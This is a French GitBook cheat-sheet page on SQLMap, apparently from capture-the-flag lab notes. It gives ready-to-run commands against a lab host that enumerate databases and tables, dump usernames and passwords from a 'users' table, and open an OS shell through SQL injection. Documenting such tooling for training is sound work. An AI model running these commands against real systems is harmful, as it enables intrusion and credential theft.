---
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# SQLMap

{% hint style="info" %}
**SQLMap** est un outil de test de pénétration open-source spécifiquement conçu pour détecter et exploiter les vulnérabilités liées aux injections SQL dans les applications web. Il automatise le processus de détection et d'exploitation des failles SQL en interagissant avec les bases de données sous-jacentes. SQLMap est utilisé par les professionnels de la sécurité informatique et les chercheurs en sécurité pour évaluer la sécurité des applications web en identifiant et en exploitant les failles de sécurité liées à SQL.
{% endhint %}

## Lister les bases de données :

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' --dbs --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt"
```

<figure><img src="../../.gitbook/assets/image (2007).png" alt=""><figcaption></figcaption></figure>

## Chercher les tables dans une base de données donnée :

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' -D darkhole_2 --tables --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt"
```

<figure><img src="../../.gitbook/assets/image (2008).png" alt=""><figcaption></figcaption></figure>

## Chercher les colonnes dans une table spécifique :

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' -D darkhole_2 --columns --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt"
```

<figure><img src="../../.gitbook/assets/image (2009).png" alt=""><figcaption></figcaption></figure>

## Dump des utilisateurs et des mots de passe de la table "users" :

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' -D darkhole_2 --columns --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt" -T users -C username,password --dump
```

<figure><img src="../../.gitbook/assets/image (2010).png" alt=""><figcaption></figcaption></figure>

## Console interactive :

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt" --os-shell --batch
```

## Paramètres intéressants:

#### Indiquer le niveau de risque et de profondeur de l'attaque :

```bash
sqlmap -u 'http://192.168.71.147/dashboard.php?id=1' --cookie "PHPSESSID=s9f7kln1lfhumqfo556rs7svvt" --dbms mysql --risk 3 --level 4
```

#### Si on connaît le type de base de données avec le paramètre :

<pre class="language-bash"><code class="lang-bash"><strong>--dbms mysql
</strong></code></pre>

#### Pour tester tous les types d'attaques sans demande chaque fois :

```bash
--batch
```

### Toutes les notes

<table><thead><tr><th data-type="content-ref"></th></tr></thead><tbody><tr><td><a href="injection-sql-sqlite-sqlmap.md">injection-sql-sqlite-sqlmap.md</a></td></tr><tr><td><a href="injection-sql-sqlmap-et-manuel.md">injection-sql-sqlmap-et-manuel.md</a></td></tr></tbody></table>
